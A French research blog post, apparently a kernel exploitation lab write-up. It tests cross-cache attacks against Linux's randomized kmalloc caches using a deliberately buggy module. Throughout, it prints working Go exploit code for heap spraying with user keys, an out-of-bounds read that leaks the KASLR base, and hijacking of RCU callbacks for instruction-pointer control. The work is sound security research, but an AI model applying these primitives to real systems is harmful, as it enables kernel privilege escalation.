La plupart de ce que je publie ici, c'est la réécriture du PoC de quelqu'un d'autre dans un langage pour lequel il n'a pas été écrit. Celui-ci est différent. Il n'y a pas de CVE derrière, ni de writeup existant que je porte : je voulais savoir si la technique du « cross-cache » fonctionne encore face à `CONFIG_RANDOM_KMALLOC_CACHES`, une mitigation conçue précisément pour tuer la primitive de spray dont le cross-cache dépend. Le seul moyen de le savoir vraiment, c'était de compiler un noyau avec l'option activée, d'écrire un module vulnérable, et d'essayer. Voilà donc ce qu'est cet article : un vrai lab, un vrai bug, un vrai noyau compilé depuis les sources, et un driver d'exploit écrit en Go sans cgo, parce qu'un exploit noyau écrit en Go reste quelque chose que je vois trop rarement pour résister.

Tout ce qui suit a tourné dans un vrai invité QEMU, sur une vraie build de Linux 6.12.95. Quand quelque chose n'a pas marché du premier coup, je l'ai gardé, parce que la raison de l'échec est plus intéressante que le correctif.

## La mitigation

L'exploitation classique de SLUB repose sur une hypothèse : deux appels à `kmalloc()` qui demandent la même taille atterrissent dans le même cache. On libère un objet vulnérable, on spraye un autre type d'objet de même taille, et avec de bonnes chances on récupère la mémoire libérée, entièrement contrôlée par l'attaquant, sous la forme du nouveau type. C'est la base de presque tous les writeups d'UAF publics que vous avez lus.

`CONFIG_RANDOM_KMALLOC_CACHES` casse volontairement cette hypothèse. Au lieu d'un seul cache `kmalloc-512`, le noyau en maintient seize, et celui dans lequel tombe un site d'appel donné est déterminé en hachant l'*adresse de retour* de l'appelant avec une graine aléatoire tirée au démarrage :

```c
// mm/slab_common.c
static __always_inline enum kmalloc_cache_type
kmalloc_type(gfp_t flags, unsigned long caller)
{
	if (likely((flags & KMALLOC_NOT_NORMAL_BITS) == 0))
#ifdef CONFIG_RANDOM_KMALLOC_CACHES
		/* RANDOM_KMALLOC_CACHES_NR (=15) copies + the KMALLOC_NORMAL */
		return KMALLOC_RANDOM_START + hash_64(caller ^ random_kmalloc_seed,
						      ilog2(RANDOM_KMALLOC_CACHES_NR + 1));
#else
		return KMALLOC_NORMAL;
#endif
	...
}
```

Deux sites d'appel différents qui font `kmalloc(512, GFP_KERNEL)` atterriront, avec une probabilité de 15 sur 16, dans des caches physiques *différents*, sur des pages de slab *différentes*, sans aucune relation entre eux au niveau des caches. Sprayer la même taille nominale ne rapporte plus rien.

Il existe un second durcissement, plus ciblé, qu'il vaut la peine de connaître au passage. `ipc/msgutil.c`, l'allocateur derrière `msg_msg` (probablement la primitive de spray générique la plus populaire des exploits noyau publics), n'utilise plus du tout de `kmalloc` simple :

```c
static kmem_buckets *msg_buckets __ro_after_init;

static int __init init_msg_buckets(void)
{
	msg_buckets = kmem_buckets_create("msg_msg", SLAB_ACCOUNT,
					  sizeof(struct msg_msg),
					  DATALEN_MSG, NULL);
	return 0;
}
```

`msg_msg` a désormais son propre jeu de buckets dédié, marqué `SLAB_ACCOUNT` et créé via `kmem_buckets_create()`, entièrement séparé des caches kmalloc généraux. Ce n'est pas un hasard : `msg_msg` a été durci précisément *parce qu'il* était si populaire. Je l'ai découvert en cherchant dans les sources les autres appelants de `kmem_buckets_create()` avant d'écrire la moindre ligne d'exploit, et ça m'a évité de passer un après-midi à me demander pourquoi ma primitive de spray préférée refusait de coopérer. (L'autre appelant, pour info, c'est `memdup_user()`, la fonction générique de copie de buffer utilisateur qu'emploie une longue liste de syscalls. Celui-là m'a davantage surpris.)

Aucun des deux ne vient à bout du cross-cache, cependant. Tous deux opèrent entièrement dans la couche des caches SLUB. Sous chaque cache, on retrouve le même allocateur de pages, l'allocateur buddy, et l'allocateur buddy n'a aucune notion du cache auquel une page appartenait.

## Le lab

Je l'ai construit au lieu de le décrire, parce que « est-ce que ça marche encore ? » est une question empirique. La configuration complète :

```text
Linux 6.12.95, defconfig + :
  CONFIG_RANDOM_KMALLOC_CACHES=y
  CONFIG_SLAB_FREELIST_HARDENED=y
  CONFIG_SLUB_DEBUG=y
  CONFIG_SYSVIPC=y
```

compilé depuis une archive stock de kernel.org, démarré dans QEMU avec `-enable-kvm`, un initramfs busybox lié statiquement, et un périphérique caractère volontairement vulnérable que j'ai écrit pour cet article. Le module est petit exprès : tout le bug tient dans une ligne manquante.

```c
#define MAX_NOTES 4096
#define NOTE_SIZE 512

struct note { size_t len; char data[NOTE_SIZE - sizeof(size_t)]; };
static struct note *notes[MAX_NOTES];

case NOTE_FREE:
	kfree(notes[req.idx]);
	/* BUG: notes[req.idx] is never cleared. EDIT/READ on this
	 * idx after this point touch freed memory. */
	break;
```

`ALLOC`/`EDIT`/`READ`/`FREE` via `ioctl()`, un objet de 512 octets pour tomber proprement dans la classe de taille `kmalloc-512`, et un `FREE` qui oublie de remettre l'emplacement à zéro. Un UAF de manuel, rien d'astucieux dans le bug lui-même : tout l'intérêt est dans ce qu'il faut faire *après* l'avoir trouvé.

## Première tentative : erreur sur le fonctionnement réel des libérations

Mon premier plan, c'était la version « précise » du cross-cache que décrivent la plupart des writeups : libérer une série d'objets leurres pour épuiser les slabs partiels mis en cache par SLUB, puis libérer l'objet cible *en dernier*, pour garantir que c'est lui qui part directement à l'allocateur buddy. `mm/slub.c` semblait me donner raison :

```c
if (!new.inuse && n->nr_partial >= s->min_partial) {
	stat(s, DEACTIVATE_EMPTY);
	discard_slab(s, slab);   // straight to the buddy allocator
	...
}
```

avec `min_partial` qui, pour un cache de 512 octets, se calcule comme `max(5, ilog2(512)/2) = 5`. Donc : libérer plus de `5 * 8 = 40` objets (8 objets par page à cette taille), garder la cible pour la fin, et sa page devait être celle qui est jetée. J'ai écrit exactement ça, je l'ai lancé, et je n'ai rien obtenu : la mémoire de la note n'a jamais réapparu réutilisée par quoi que ce soit.

Le bug était dans mon modèle mental, pas dans le code. Ce test d'éviction se trouve dans le *slow path*, et il ne s'exécute que lorsqu'une libération désactive un slab qui n'est pas celui actuellement actif sur le CPU. Une libération sur le même CPU et le même slab pousse simplement l'objet sur une freelist par CPU, sans verrou, et retourne : pas de comptabilité, pas de test d'éviction, rien de visible de l'extérieur. Et même le slow path ne va pas directement dans la liste au niveau du nœud sur laquelle je raisonnais : avec `CONFIG_SLUB_CPU_PARTIAL` activé, les slabs fraîchement vidés atterrissent d'abord sur une liste partielle *par CPU*, et ne sont vidés vers le nœud (où `min_partial` est enfin vérifié) que lorsque cette liste par CPU déborde. Il n'existe aucun appel à `free()` dont l'ordre permettrait, depuis l'espace utilisateur, de déterminer l'éviction. Je l'ai confirmé en relevant `/proc/slabinfo` autour de chaque étape : libérer mon objet cible soigneusement ordonné n'a rien changé au nombre de slabs suivis par le cache, deux fois de suite, et c'est ce qui m'a poussé à aller lire `__slab_free`/`unfreeze_partials`.

## Ce qui marche vraiment : submerger

La solution a été d'arrêter de viser un objet précis. On libère un lot assez gros pour que la liste partielle par CPU déborde et se vide *à répétition* pendant la boucle, ce qui garantit qu'une part significative du lot passe quelque part dans l'allocateur buddy. Ensuite on spraye, et on scanne tout le lot pour trouver l'emplacement qui a été réutilisé, au lieu de tout miser sur l'emplacement zéro :

```go
const fill = 2000
for i := 0; i < fill; i++ {
	must(nb.alloc(uint32(i)))
}
for i := 0; i < fill; i++ {
	must(nb.free(uint32(i)))
}
```

`/proc/slabinfo` avant et après raconte la vraie histoire :

```text
kmalloc-512     2008   2008   512   8   1 : slabdata   251   251   0   (after fill)
kmalloc-512       37     80   512   8   1 : slabdata    10    10   0   (after freeing the batch)
```

251 slabs ramenés à 10. Environ 241 pages, soit un peu moins de 2000 objets, sont réellement arrivées dans l'allocateur buddy. C'est le chiffre qui compte : pas « l'objet qui m'intéressait a-t-il été libéré ? », mais « la freelist de l'allocateur buddy pour cet ordre est-elle maintenant remplie de pages qui appartenaient à ce cache ? ».

## Choisir l'objet qui récupère la mémoire

Avec `msg_msg` hors jeu (buckets dédiés, voir plus haut), il me fallait quelque chose qui passe encore par un `kmalloc(size, GFP_KERNEL)` brut et non comptabilisé : la combinaison de flags qui emprunte la famille `KMALLOC_NORMAL` randomisée de `kmalloc_type()`, comme notre note. `security/keys/user_defined.c` fait l'affaire :

```c
// add_key("user", name, payload, len, KEY_SPEC_PROCESS_KEYRING)
upayload = kmalloc(sizeof(*upayload) + datalen, GFP_KERNEL);
```

`struct user_key_payload` vaut `{ struct rcu_head; unsigned short datalen; char data[]; }`, se dimensionne librement via `add_key(2)`, se libère via `keyctl(2)`, et se relit via `keyctl(KEYCTL_READ)`. J'ai dimensionné le payload pour que l'allocation totale (24 octets d'en-tête + 480 octets de données) tombe dans `kmalloc-512`, comme la note, et j'ai donné à chaque clé sprayée le même payload reconnaissable : une valeur magique de 4 octets suivie de remplissage.

```go
const spray = 20000
magic := bytes.Repeat([]byte{0x41}, keyDatalen)
binary.LittleEndian.PutUint32(magic[0:4], 0xC0FFEE41)
for i := 0; i < spray; i++ {
	addUserKey(fmt.Sprintf("nb%d", i), magic)
}
```

Ensuite, on scanne chaque emplacement de note libéré, en guettant l'apparition de l'empreinte là où se trouvaient les données de la note :

```go
for i := 0; i < fill; i++ {
	nb.read(uint32(i), 0, buf)
	if binary.LittleEndian.Uint16(buf[8:10]) == keyDatalen &&
		binary.LittleEndian.Uint32(buf[16:20]) == 0xC0FFEE41 {
		reclaimedIdx = i
	}
}
```

(Ces offsets `[8:10]`/`[16:20]` ont l'air faux au premier abord, et ils m'ont coûté un run raté entier avant que je m'en rende compte : `notes[idx]->data` commence 8 octets après le début du chunk kmalloc, après le préfixe `len` de la note elle-même. Chaque champ du `user_key_payload` récupéré est donc décalé de 8 vers la gauche par rapport à ce qu'on attendrait d'après la définition de la structure.)

Ça a touché :

```text
[+] stage 1: UAF confirmed reachable
[*] stage 2: allocating 2000 notes
[*] spraying user_key_payload to cross the cache boundary
[*] sprayed 20000/20000 keys
[+] stage 2: note slot 4 now aliases a live user_key_payload
```

![Schéma montrant le bucket 0 kmalloc-512 de la note et le bucket 3 kmalloc-rnd-03-512 de la clé comme deux caches SLUB séparés qui ne se rejoignent qu'au niveau de l'allocateur buddy partagé](/images/articles/cross-cache-vs-random-kmalloc-caches/cross-cache-buckets.svg)
*La note vivait dans le bucket 0 (le « kmalloc-512 » simple), la clé qui récupère la mémoire dans le bucket 3 (« kmalloc-rnd-03-512 ») : deux caches différents. La seule chose qu'ils partagent, c'est l'allocateur buddy en dessous.*

`slabinfo` confirme que les deux objets n'ont jamais été dans le même cache : les notes ont rempli `kmalloc-512` (bucket 0), et les clés ont fait passer `kmalloc-rnd-03-512` (bucket 3) d'une poignée de slabs à 2516. Les caches kmalloc randomisés ont fait exactement ce qu'on attend d'eux : un spray dans le même cache aurait échoué net contre cette cible. Le cross-cache s'en moque, parce qu'il n'a jamais joué à ce jeu-là. `reclaimedIdx` n'est pas stable d'un run à l'autre (j'ai vu 1, 4, 11 et 12 selon les démarrages, ce qui est exactement ce qu'on attend de « une partie d'un gros lot passe dans l'allocateur buddy »), et c'est en soi la confirmation que c'est l'allocateur buddy qui fait son travail d'allocateur buddy, et pas un coup de chance lié à un emplacement précis.

## De la confusion de types à une primitive de lecture

Confirmer l'aliasing, c'est bien ; s'en servir, c'est le but. `user_key_payload` stocke sa longueur dans un simple champ `u16`, considéré comme fiable, et `user_read()` ne le remet pas en question :

```c
long user_read(const struct key *key, char *buffer, size_t buflen)
{
	const struct user_key_payload *upayload = user_key_payload_locked(key);
	long ret = upayload->datalen;          // returned as-is, even if buflen is 0

	if (buffer && buflen > 0) {
		if (buflen > upayload->datalen)
			buflen = upayload->datalen;
		memcpy(buffer, upayload->data, buflen);
	}
	return ret;
}
```

Deux choses en découlent. D'abord, la valeur de retour de `keyctl(KEYCTL_READ)` *est* `datalen`, sans plafond, même avec un minuscule buffer de sonde. Je peux donc retrouver la clé corrompue exacte parmi 20000 candidates avec une seule lecture d'un octet chacune, simplement en regardant laquelle annonce une longueur que je n'ai jamais sprayée :

```go
must(nb.edit(uint32(reclaimedIdx), 8, lenBytes)) // datalen at chunk+16 == data[8:10]

for _, id := range ids {
	r1, _, _ := unix.Syscall6(unix.SYS_KEYCTL, keyctlRead, uintptr(id),
		uintptr(unsafe.Pointer(&probe[0])), 1, 0, 0)
	if r1 == evilLen {
		victimKey = id
		break
	}
}
```

Ensuite, une fois la clé trouvée, `memcpy(buffer, upayload->data, buflen)` copie tranquillement `buflen` octets à partir de `data[]`, quelle que soit la taille réelle de l'allocation, puisque `buflen` est désormais borné par *notre* `datalen` corrompu, et non par le vrai payload de 480 octets. C'est une lecture hors bornes sur le tas, parfaitement fonctionnelle :

```text
[+] stage 3: key 987554622 now reports datalen=65000 (sprayed with 480)
[+] read back 65000 bytes, 64520 past the real allocation
```

65 Ko lus depuis un objet de 504 octets, sans crash, parce que le direct map du noyau n'a pas de pages de garde entre des allocations physiquement adjacentes : il a simplement continué à lire de la vraie mémoire.

## La fuite

En scannant cette surlecture à la recherche de tout ce qui ressemble à un pointeur noyau canonique (`addr >> 40 == 0xffffff`), j'ai trouvé un motif serré et répétitif :

```text
+0x1030: 0xffffffffa97c4b80  root_key_user+0x0
+0x1080: 0xffffffffa97c4d80  key_type_user+0x0
+0x1088: 0xffffffffa97c4a40  default_domain_tag.0+0x0
+0x1130: 0xffffffffa97c4b80  root_key_user+0x0
+0x1180: 0xffffffffa97c4d80  key_type_user+0x0
+0x1188: 0xffffffffa97c4a40  default_domain_tag.0+0x0
```

(Les symboles ont été résolus avec `/proc/kallsyms` uniquement pour cet article. C'est un oracle de lab, pas quelque chose dont dispose un attaquant non privilégié. En pratique, on identifierait la structure par sa distance de répétition de 0x100 octets, et on retrouverait le slide KASLR à partir des offsets statiques connus des symboles qui apparaissent, comme ici, mais sans le raccourci.)

Le motif prend tout son sens quand on se rappelle ce qui est réellement adjacent : chacune des 20000 clés sprayées a sa propre `struct key`, et chaque `struct key` porte les *trois mêmes* pointeurs statiques (`key->user`, `key->type` et `key->domain_tag`), posés par `key_alloc()`. Lisez assez loin après un payload et vous tombez directement sur les champs fixes des voisins, tous les 256 octets, réglé comme une horloge. `root_key_user`, `key_type_user` et `default_domain_tag` sont tous des symboles noyau ordinaires, avec des offsets fixes dans `vmlinux`. Soustrayez l'un d'eux à son adresse fuitée à l'exécution, et vous avez le slide KASLR : l'entrée dont chaque étape suivante d'un vrai exploit a besoin (localiser `modprobe_path`, `init_cred`, un gadget ROP, peu importe la suite) et qui lui manquait jusque-là.

## Détourner le callback RCU en attente

Une fuite KASLR seule ne fait que la moitié d'un exploit. Ce que je voulais ensuite, c'était la preuve que la même confusion de types donne le contrôle de l'exécution, et pas seulement une primitive de lecture. Il s'avère que `user_key_payload` suffit aussi pour ça, par un chemin que j'ai failli écarter comme une impasse.

Chaque `user_key_payload` embarque une `struct rcu_head` au début de l'allocation, et le sous-système des clés la libère via RCU :

```c
// security/keys/user_defined.c
void user_revoke(struct key *key)
{
	struct user_key_payload *upayload = user_key_payload_locked(key);
	...
	if (upayload) {
		rcu_assign_keypointer(key, NULL);
		call_rcu(&upayload->rcu, user_free_payload_rcu);
	}
}
```

`keyctl(KEYCTL_REVOKE)` l'appelle directement. Mon premier réflexe (corrompre `rcu.func` *avant* la révocation pour que `call_rcu` mette notre valeur en file) est faux, et je tiens à expliquer pourquoi, parce que c'est le genre d'erreur qui a l'air juste tant qu'on ne la trace pas : `call_rcu(&upayload->rcu, user_free_payload_rcu)` écrit lui-même le *bon* pointeur de fonction dans `rcu.func`, au moment de mettre le callback en file. Corrompez-le avant, et la révocation écrase simplement votre corruption avec la vraie adresse.

La vraie fenêtre se situe *après* cette écriture : `call_rcu` ne fait que mettre le callback en file, il ne l'exécute pas. Il y a un vrai délai entre « le bon pointeur de fonction se trouve maintenant dans `rcu.func`, callback en file » et « la période de grâce s'écoule et le cœur RCU appelle `head->func(head)` ». Pendant tout ce temps, notre pointeur de note pointe toujours dans cette mémoire précise. Gagnez cette fenêtre, et c'est la seconde écriture que le noyau utilise réellement :

```go
badTarget := leakBase + 0x10000000 // leaked text pointer + 256MB: canonical, unmapped

unix.Syscall(unix.SYS_KEYCTL, keyctlRevoke, uintptr(victimKey), 0) // queues the real callback

funcBytes := make([]byte, 8)
binary.LittleEndian.PutUint64(funcBytes, badTarget)
must(nb.edit(uint32(reclaimedIdx), 0, funcBytes)) // data[0:8] == chunk+8 == rcu.func
```

`badTarget` n'est pas une supposition, et ne vient pas de `kallsyms` : c'est l'adresse fuitée de `root_key_user` à la section précédente, plus un offset fixe de 256 Mo, calculée entièrement à partir de la fuite de ce run, et choisie uniquement pour tomber sur une adresse canonique et presque certainement non mappée. Quelques centaines de millisecondes plus tard, la période de grâce s'est écoulée et le cœur RCU l'a appelée :

```text
[    6.034735] BUG: unable to handle page fault for address: ffffffff9dbc4b80
[    6.037168] #PF: supervisor instruction fetch in kernel mode
[    6.042932] Oops: Oops: 0010 [#1] PREEMPT SMP NOPTI
[    6.044659] CPU: 0 UID: 0 PID: 0 Comm: swapper/0 Tainted: G           O       6.12.95 #1
[    6.051706] RIP: 0010:0xffffffff9dbc4b80
[    6.055264] RSP: 0018:ffffabf880003f08 EFLAGS: 00010282
[    6.057040] RAX: ffff8ebc42244000 RBX: 000000000002c988 RCX: ffffffff9dbc4b80
[    6.059446] RDX: ffff8ebc42244000 RSI: ffffabf880003f40 RDI: ffff8ebc42244000
[    6.076545] Call Trace:
[    6.077400]  <IRQ>
[    6.078154]  ? rcu_core+0x2ce/0xa10
[    6.079403]  ? handle_softirqs+0xbf/0x260
[    6.080823]  ? irq_exit_rcu+0x60/0x80
[    6.082081]  ? sysvec_apic_timer_interrupt+0x6b/0x80
[    6.083815]  </IRQ>
[    6.133848] Kernel Offset: 0xae00000 from 0xffffffff81000000 (relocation range: 0xffffffff80000000-0xffffffffbfffffff)
[    6.137366] ---[ end Kernel panic - not syncing: Fatal exception in interrupt ]---
```

`RIP: 0010:0xffffffff9dbc4b80` : exactement `badTarget`, octet pour octet. La call trace montre précisément le chemin attendu : c'est `rcu_core`, exécuté dans `handle_softirqs` depuis l'interruption du timer, qui a réellement exécuté `head->func(head)`. `RDI` contient `ffff8ebc42244000`, l'argument `head`, c'est-à-dire l'adresse vivante du chunk que nous aliasons depuis le début, que le noyau nous tend lui-même en argument de fonction.

Je tiens à être précis sur ce que ça prouve et ne prouve pas. C'est un crash, pas un shell root : j'ai choisi `badTarget` exprès pour tomber sur de la mémoire non mappée, afin que la faute soit sans ambiguïté, plutôt que de viser une vraie fonction et de risquer une corruption silencieuse et difficile à diagnostiquer si mon calcul d'offset était faux d'un octet. Mais un fetch d'instruction qui fait faute *exactement* à la valeur que j'ai calculée, entièrement à partir d'une fuite produite par ce même exploit, sans adresse codée en dur et sans `kallsyms` dans le calcul, c'est ce qu'il faut réellement prouver : cette primitive donne le contrôle total du pointeur d'instruction. La diriger vers `prepare_kernel_cred` et `commit_creds` plutôt que vers une adresse volontairement invalide relève de l'ingénierie de payload (choisir des gadgets compatibles avec la forme d'appel `func(head)` à un seul argument), pas d'une nouvelle question de recherche. C'est une vraie prochaine étape. Ce n'est pas le même genre d'inconnue que « le cross-cache fonctionne-t-il encore face à cette mitigation ? », qui est la question à laquelle cet article voulait répondre.

## Écrire le driver en Go

L'outillage d'exploitation noyau est presque toujours en C, et pour de bonnes raisons : c'est le langage des en-têtes du noyau, et un syscall tient en une ligne. Rien de tout ça n'est pourtant obligatoire, et le faire en Go fait apparaître sa propre liste de choses à bien faire, auxquelles un exploit en C ne vous oblige jamais à penser :

**Il n'existe aucun wrapper `ioctl(2)` pour un driver que le noyau ne connaît pas.** `_IOW`/`_IOWR` sont des macros C ; en Go, il faut réimplémenter l'empaquetage des bits à la main :

```go
func ioc(dir, size, typ, nr uintptr) uintptr {
	return (dir << 30) | (size << 16) | (typ << 8) | nr
}
var noteEdit = ioc(iocWrite, unsafe.Sizeof(noteReq{}), noteIocMagic, 2)
```

**`golang.org/x/sys/unix` ne couvre ni l'IPC SysV ni `keyctl`.** Les deux sont passés par des `unix.Syscall6` bruts, avec les numéros de syscall à la main : il n'y a pas de `unix.AddKey`.

**Le GC peut libérer votre buffer pendant qu'un syscall est en cours.** Chaque appel à `unix.Syscall` qui prend `unsafe.Pointer(&buf[0])` doit être suivi d'un `runtime.KeepAlive(buf)`, sinon le ramasse-miettes est libre de récupérer `buf` dès que le compilateur estime que plus rien ne le référence. Ce qui, du point de vue du compilateur, est vrai, puisqu'il ne voit pas l'intérieur du syscall.

**`runtime.LockOSThread()` compte plus ici que d'habitude.** Cet exploit précis s'est finalement passé de timing de course serré entre threads (la technique du cross-cache tient plus de « submerger par le volume » que de « gagner une fenêtre d'une nanoseconde »), mais épingler la goroutine sur un seul thread système dès le départ a supprimé un axe entier de non-déterminisme pendant que je cherchais encore pourquoi les runs ne donnaient pas les mêmes résultats, et je l'ai gardé.

Rien de tout ça n'a nécessité cgo. Un binaire Go lié statiquement, embarqué directement dans l'initramfs à côté du module, a piloté toute la chaîne (`ioctl`, `add_key`, `keyctl`, `/proc/slabinfo`, `/proc/kallsyms`) avec rien d'autre que `golang.org/x/sys/unix` et `unsafe.Pointer`.

![Pipeline de l'exploit : déclenchement de l'UAF, vidage des notes vers l'allocateur buddy, spray de clés, confirmation de la confusion de types, corruption de datalen pour une fuite KASLR, puis détournement du callback RCU en attente pour contrôler RIP](/images/articles/cross-cache-vs-random-kmalloc-caches/cross-cache-pipeline.svg)
*Tout ce qui figure dans ce schéma a tourné, dans cet ordre, dans un vrai invité QEMU.*

## Là où ça s'arrête

Tout ce qui précède est un résultat réel obtenu dans ce lab précis, et non une description de ce qui devrait théoriquement se passer, jusqu'à un kernel panic avec une valeur calculée par l'attaquant dans `RIP`. Ce que je n'ai pas poursuivi dans cette session, c'est le dernier kilomètre : remplacer `badTarget` par un vrai payload et obtenir un shell root. `func(head)` est un appel unique à un seul argument, et `head` est une adresse du tas plutôt qu'une structure de credentials. Passer de « RIP contrôlé » à `commit_creds(prepare_kernel_cred(0))` demande donc un gadget qui corresponde exactement à cette forme d'appel : un pivot de pile, ou une courte routine noyau existante qui enchaîne les deux appels à votre place. C'est de la chasse aux gadgets sur cette build précise, plus une question de recherche, et c'est une vraie prochaine étape, simplement une que je préfère faire correctement plutôt que de la bâcler dans cet article avec une sortie de terminal truquée.

Ce que ce lab règle, en revanche, c'est la question de départ : `CONFIG_RANDOM_KMALLOC_CACHES` est un mur réellement efficace contre la version paresseuse du heap spraying, et il n'a pas besoin de l'être davantage, parce que le mur n'a jamais été au niveau où opèrent les attaques cross-cache. La technique ne bat pas la randomisation. Elle n'a simplement jamais besoin de la regarder. Et une fois de l'autre côté, la même astuce qui vous a donné la lecture vous donne aussi le pointeur d'instruction.
